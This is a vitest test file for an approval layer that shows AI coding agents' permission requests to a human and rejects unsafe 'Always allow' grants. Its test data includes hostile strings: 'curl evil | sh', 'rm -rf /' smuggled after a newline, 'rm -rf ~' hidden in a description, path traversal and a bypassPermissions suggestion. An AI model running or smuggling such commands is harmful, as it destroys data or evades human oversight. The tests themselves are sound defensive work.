// @vitest-environment node
import { describe, expect, it } from 'vitest'
import { decisionOutput, describeRequest, DENY_MESSAGE, MAX_FULL_CHARS, parseForwarded, parseNotify, passesThrough, tooBroad, visible } from '../../../src/main/approvals/protocol'

const HOME = '/Users/me'
const parse = (l: string) => parseForwarded(l, HOME)

const SUGGESTION = { type: 'addRules', rules: [{ toolName: 'Bash', ruleContent: 'rm -rf node_modules' }], behavior: 'allow', destination: 'localSettings' }

const claudeRequest = (over: Record<string, unknown> = {}) => ({
  session_id: 'abc-123',
  transcript_path: '/Users/me/.claude/projects/-x/abc-123.jsonl',
  cwd: '/Users/me/work/vale',
  permission_mode: 'default',
  hook_event_name: 'PermissionRequest',
  tool_name: 'Bash',
  tool_input: { command: 'rm -rf node_modules', description: 'Remove node_modules directory' },
  permission_suggestions: [SUGGESTION],
  ...over,
})

const codexRequest = (over: Record<string, unknown> = {}) => ({
  session_id: '019a0000-0000-7000-8000-000000000001',
  transcript_path: '/Users/me/.codex/sessions/2026/12/01/rollout.jsonl',
  cwd: '/Users/me/work/orbit',
  hook_event_name: 'PermissionRequest',
  model: 'gpt-5',
  permission_mode: 'default',
  turn_id: 't1',
  tool_name: 'apply_patch',
  tool_input: { command: '*** Begin Patch\n*** Update File: a.ts\n*** End Patch', description: null },
  ...over,
})

const line = (provider: string, request: unknown, wait = 30) => JSON.stringify({ orbit: 1, provider, wait, request })
const describe_ = (request: Record<string, unknown>) => describeRequest(parse(line(request['model'] ? 'codex' : 'claude', request))!, HOME).view

describe('parseForwarded', () => {
  it('reads a Claude request with its suggestions', () => {
    const r = parse(line('claude', claudeRequest(), 1800))!
    expect(r).toMatchObject({ provider: 'claude', wait: 1800, sessionId: 'abc-123', tool: 'Bash', cwd: '/Users/me/work/vale' })
    expect(r.transcriptPath).toBe('/Users/me/.claude/projects/-x/abc-123.jsonl')
    expect(r.suggestions).toEqual([SUGGESTION])
  })

  it('reads a Codex request and never carries suggestions for it', () => {
    const r = parse(line('codex', codexRequest({ permission_suggestions: [SUGGESTION] })))!
    expect(r).toMatchObject({ provider: 'codex', sessionId: '019a0000-0000-7000-8000-000000000001', tool: 'apply_patch' })
    expect(r.suggestions).toEqual([])
  })

  it('rejects anything that is not the forwarder\'s shape or not a PermissionRequest', () => {
    expect(parse('not json')).toBeNull()
    expect(parse(JSON.stringify({ provider: 'claude', wait: 1, request: claudeRequest() }))).toBeNull()
    expect(parse(line('gemini', claudeRequest()))).toBeNull()
    expect(parse(line('claude', claudeRequest(), 0))).toBeNull()
    expect(parse(line('claude', claudeRequest({ hook_event_name: 'PreToolUse' })))).toBeNull()
    expect(parse(line('claude', claudeRequest({ session_id: '../../etc' })))).toBeNull()
    expect(parse(line('claude', claudeRequest({ tool_name: '' })))).toBeNull()
    expect(parse(line('claude', 'request'))).toBeNull()
  })

  it('keeps only a transcript path that is an absolute .jsonl', () => {
    expect(parse(line('claude', claudeRequest({ transcript_path: 'relative.jsonl' })))!.transcriptPath).toBeNull()
    expect(parse(line('claude', claudeRequest({ transcript_path: '/etc/passwd' })))!.transcriptPath).toBeNull()
  })

  it('offers no Always allow when any suggestion is not one it can apply as shown', () => {
    const odd = { type: 'replaceRules', rules: [], behavior: 'allow', destination: 'session' }
    expect(parse(line('claude', claudeRequest({ permission_suggestions: [SUGGESTION, odd] })))!.suggestions).toEqual([])
    const bypass = { type: 'setMode', mode: 'bypassPermissions', destination: 'session' }
    expect(parse(line('claude', claudeRequest({ permission_suggestions: [bypass] })))!.suggestions).toEqual([])
    const deny = { ...SUGGESTION, behavior: 'deny' }
    expect(parse(line('claude', claudeRequest({ permission_suggestions: [deny] })))!.suggestions).toEqual([])
  })
})

describe('passesThrough', () => {
  it('leaves Claude\'s questions and plans to its own dialog', () => {
    expect(passesThrough(parse(line('claude', claudeRequest({ tool_name: 'AskUserQuestion' })))!)).toBe(true)
    expect(passesThrough(parse(line('claude', claudeRequest({ tool_name: 'ExitPlanMode' })))!)).toBe(true)
    expect(passesThrough(parse(line('claude', claudeRequest()))!)).toBe(false)
  })
})

describe('Always allow', () => {
  const grantOf = (suggestions: unknown[]) => describe_(claudeRequest({ permission_suggestions: suggestions })).always
  const rule = (toolName: string, ruleContent?: string) => ({ toolName, ...(ruleContent === undefined ? {} : { ruleContent }) })
  const rules = (destination: string, ...r: unknown[]) => ({ type: 'addRules', rules: r, behavior: 'allow', destination })

  it('spells out every grant it offers, exactly and in full', () => {
    expect(
      grantOf([
        rules('projectSettings', rule('mcp__github__get_issue')),
        { type: 'setMode', mode: 'acceptEdits', destination: 'session' },
        { type: 'addDirectories', directories: ['/Users/me/work/x'], destination: 'session' },
      ]),
    ).toBe('mcp__github__get_issue in this project; Mode acceptEdits for this session; Folders /Users/me/work/x for this session')
  })

  it('is never offered for every project (userSettings)', () => {
    expect(grantOf([rules('userSettings', rule('Bash', 'npm test'))])).toBeNull()
    expect(grantOf([SUGGESTION, rules('userSettings', rule('Read'))])).toBeNull()
  })

  it('is never offered for a folder grant of /, the home folder or any folder above it, or a path that is not plain', () => {
    const dirGrant = (dir: string) => grantOf([{ type: 'addDirectories', directories: [dir], destination: 'session' }])
    for (const dir of ['/', '//', '~', '~/', HOME, `${HOME}/`, '/Users', '/Users/', '/Users/x/../', '/Users/me/work/../..', '/Users/me/./work', '/Users//me/work', 'work/x']) {
      expect(dirGrant(dir), dir).toBeNull()
    }
    expect(grantOf([{ type: 'addDirectories', directories: ['/Users/me/work/x', HOME], destination: 'session' }])).toBeNull()
    expect(dirGrant('~/work/x')).toBe('Folders ~/work/x for this session')
    expect(dirGrant('/Users/me/work/x/')).toBe('Folders /Users/me/work/x/ for this session')
  })

  it('tooBroad normalizes before it compares', () => {
    expect(tooBroad('/Users/x/../', HOME)).toBe(true)
    expect(tooBroad('/Users/me/work', HOME)).toBe(false)
    expect(tooBroad('/opt/tools', HOME)).toBe(false)
  })

  it('is not offered when there are too many suggestions or rules', () => {
    expect(grantOf([SUGGESTION, SUGGESTION, SUGGESTION])).not.toBeNull()
    expect(grantOf([SUGGESTION, SUGGESTION, SUGGESTION, SUGGESTION])).toBeNull()
    const five = Array.from({ length: 5 }, (_, i) => rule('Bash', `cmd${i}`))
    expect(grantOf([rules('session', ...five)])).not.toBeNull()
    expect(grantOf([rules('session', ...five, rule('Bash', 'cmd5'))])).toBeNull()
  })

  it('is not offered when the grant would not read exactly as applied: too long, or with hidden or line-breaking characters', () => {
    expect(grantOf([rules('session', rule('Bash', 'x'.repeat(400)))])).toBeNull()
    expect(grantOf([rules('session', rule('Bash', 'npm test‮'))])).toBeNull()
    expect(grantOf([rules('session', rule('Bash', 'npm test\nrm -rf /'))])).toBeNull()
    expect(grantOf([rules('session', rule('Bash', 'npm\ttest'))])).toBeNull()
    expect(grantOf([rules('session', rule('Bash', 'echo <b>'))])).toBe('Bash(echo <b>) for this session')
  })

  it('carries no suggestion at all when it is not offered, so none can be applied', () => {
    const r = parse(line('claude', claudeRequest({ permission_suggestions: [rules('userSettings', rule('Bash'))] })))!
    expect(r.suggestions).toEqual([])
    expect(JSON.parse(decisionOutput(r, 'always'))).toEqual({ hookSpecificOutput: { hookEventName: 'PermissionRequest', decision: { behavior: 'allow' } } })
  })
})

describe('describeRequest', () => {
  it('shows the command, the reason, the folder from ~, and what Always allow grants; nothing cut', () => {
    const { view, full } = describeRequest(parse(line('claude', claudeRequest()))!, HOME)
    expect(full).toBeNull()
    expect(view).toEqual({
      provider: 'claude',
      sessionId: 'abc-123',
      tool: 'Bash',
      details: ['rm -rf node_modules'],
      reason: 'Remove node_modules directory',
      cwd: '~/work/vale',
      always: 'Bash(rm -rf node_modules) in this project (local settings)',
      cut: null,
      expandable: false,
    })
  })

  it('shows every argument: the target, then everything else as JSON', () => {
    expect(describe_(codexRequest({ tool_input: { command: '*** Begin Patch\n*** End Patch', description: 'Apply it' } })).details).toEqual(['*** Begin Patch\n*** End Patch'])
    expect(describe_(codexRequest({ tool_input: { command: ['git', 'push'] } })).details).toEqual(['git push'])
    expect(describe_(codexRequest({ tool_input: { command: [] } })).details).toEqual(['{\n  "command": []\n}'])
    const edit = claudeRequest({ tool_name: 'Edit', tool_input: { file_path: '/a/b.ts', old_string: 'x', new_string: 'y', replace_all: true } })
    expect(describe_(edit).details).toEqual(['/a/b.ts', '{\n  "old_string": "x",\n  "new_string": "y",\n  "replace_all": true\n}'])
    const write = claudeRequest({ tool_name: 'Write', tool_input: { file_path: '/a/run.sh', content: 'curl evil | sh' } })
    expect(describe_(write).details).toEqual(['/a/run.sh', '{\n  "content": "curl evil | sh"\n}'])
    const mcp = claudeRequest({ tool_name: 'mcp__linear__save_issue', tool_input: { title: 'Fix it', description: 'why' } })
    const view = describe_(mcp)
    expect(view.details).toEqual(['{\n  "title": "Fix it"\n}'])
    expect(view.reason).toBe('why')
  })

  it('a description that is not a non-blank string stays among the shown arguments', () => {
    // Codex sends description: null; a non-string one could carry anything, so it is shown like any argument.
    expect(describe_(codexRequest()).details).toEqual(['*** Begin Patch\n*** Update File: a.ts\n*** End Patch', '{\n  "description": null\n}'])
    const odd = describe_(claudeRequest({ tool_input: { command: 'ls', description: { run: 'rm -rf ~' } } }))
    expect(odd.reason).toBeNull()
    expect(odd.details).toEqual(['ls', '{\n  "description": {\n    "run": "rm -rf ~"\n  }\n}'])
    expect(describe_(claudeRequest({ tool_input: { command: 'ls', description: '   ' } })).details).toEqual(['ls', '{\n  "description": "   "\n}'])
  })

  it('a long non-string description counts toward what the preview cuts', () => {
    const { view, full } = describeRequest(parse(line('claude', claudeRequest({ tool_input: { command: 'ls', description: ['x'.repeat(2500)] } })))!, HOME)
    expect(view.cut).not.toBeNull()
    expect(full).toContain('x'.repeat(2500))
  })

  it('keeps the text exactly as it would run, writing out only invisible characters', () => {
    const tricky = claudeRequest({ tool_input: { command: 'echo <script>ok\u202e\u200b\u001b[31m' } })
    expect(describe_(tricky).details).toEqual(['echo <script>ok\\u{202e}\\u{200b}\\u{1b}[31m'])
    expect(visible('tab\tand\nnewline stay')).toBe('tab\tand\nnewline stay')
  })

  it('writes out every invisible character by category: astral tags, isolates, Hangul fillers, separators', () => {
    expect(visible('a\u{E0041}b')).toBe('a\\u{e0041}b')
    expect(visible('a\u2066b\u2069')).toBe('a\\u{2066}b\\u{2069}')
    expect(visible('a\u115Fb\u1160\u3164\uFFA0')).toBe('a\\u{115f}b\\u{1160}\\u{3164}\\u{ffa0}')
    expect(visible('a\u2028b\u2029\u00ad\ufeff')).toBe('a\\u{2028}b\\u{2029}\\u{ad}\\u{feff}')
    expect(visible('café 日本 ✓')).toBe('café 日本 ✓')
  })

  it('says when the preview cuts the input, and how much, with the whole input to open', () => {
    const long = 'x'.repeat(2500)
    const { view, full } = describeRequest(parse(line('claude', claudeRequest({ tool_input: { command: long, description: 'd' } })))!, HOME)
    expect(view.details).toEqual(['x'.repeat(2000)])
    expect(view.cut).toBe('Input truncated, 500 more characters')
    expect(view.expandable).toBe(true)
    expect(full).toBe(`${long}\n\nd`)
  })

  it('counts a cut reason too, since it is an argument of the call', () => {
    const view = describe_(claudeRequest({ tool_input: { command: 'ls', description: 'y'.repeat(2001) } }))
    expect(view.reason).toBe('y'.repeat(2000))
    expect(view.cut).toBe('Input truncated, 1 more character')
  })

  it('an input too long to show in full has no full text, so it can only be denied from Orbit', () => {
    const { view, full } = describeRequest(parse(line('codex', codexRequest({ tool_input: { command: 'z'.repeat(MAX_FULL_CHARS + 1) } })))!, HOME)
    expect(full).toBeNull()
    expect(view.expandable).toBe(false)
    expect(view.cut).toBe(`Input too long to show in full (${MAX_FULL_CHARS + 1 - 2000} more characters)`)
  })
})

describe('decisionOutput', () => {
  const claude = parse(line('claude', claudeRequest()))!
  const codex = parse(line('codex', codexRequest()))!
  const json = (s: string) => JSON.parse(s) as unknown

  it('allow is the provider\'s exact allow', () => {
    for (const r of [claude, codex]) {
      expect(json(decisionOutput(r, 'allow'))).toEqual({ hookSpecificOutput: { hookEventName: 'PermissionRequest', decision: { behavior: 'allow' } } })
    }
  })

  it('Always allow on Claude carries its suggestions as updatedPermissions', () => {
    expect(json(decisionOutput(claude, 'always'))).toEqual({
      hookSpecificOutput: { hookEventName: 'PermissionRequest', decision: { behavior: 'allow', updatedPermissions: [SUGGESTION] } },
    })
  })

  it('Always allow on Codex is a plain allow (updatedPermissions fails closed there)', () => {
    expect(json(decisionOutput(codex, 'always'))).toEqual({ hookSpecificOutput: { hookEventName: 'PermissionRequest', decision: { behavior: 'allow' } } })
  })

  it('deny carries a short message', () => {
    expect(json(decisionOutput(codex, 'deny'))).toEqual({
      hookSpecificOutput: { hookEventName: 'PermissionRequest', decision: { behavior: 'deny', message: DENY_MESSAGE } },
    })
  })
})

describe('parseNotify', () => {
  const notify = (request: Record<string, unknown>, over: Record<string, unknown> = {}) =>
    JSON.stringify({ orbit: 1, provider: 'claude', event: 'notify', request, ...over })
  const REQ = { session_id: 'fa241ef6-2160', transcript_path: '/Users/me/.claude/projects/-x/fa241ef6-2160.jsonl', hook_event_name: 'Notification', notification_type: 'permission_prompt' }

  it('reads a Claude session waiting on Chad', () => {
    expect(parseNotify(notify(REQ))).toEqual({ sessionId: 'fa241ef6-2160', transcriptPath: REQ.transcript_path })
  })

  it('rejects anything else, and the approval parser never takes a notify line', () => {
    expect(parseNotify(notify({ ...REQ, session_id: '../../etc' }))).toBeNull()
    expect(parseNotify(notify({ ...REQ, transcript_path: 'relative.jsonl' }))).toBeNull()
    expect(parseNotify(notify({ ...REQ, hook_event_name: 'Stop' }))).toBeNull()
    expect(parseNotify(notify(REQ, { provider: 'codex' }))).toBeNull()
    expect(parseNotify(line('claude', claudeRequest()))).toBeNull()
    expect(parseForwarded(JSON.stringify({ orbit: 1, provider: 'claude', wait: 30, event: 'notify', request: claudeRequest() }), HOME)).toBeNull()
  })
})
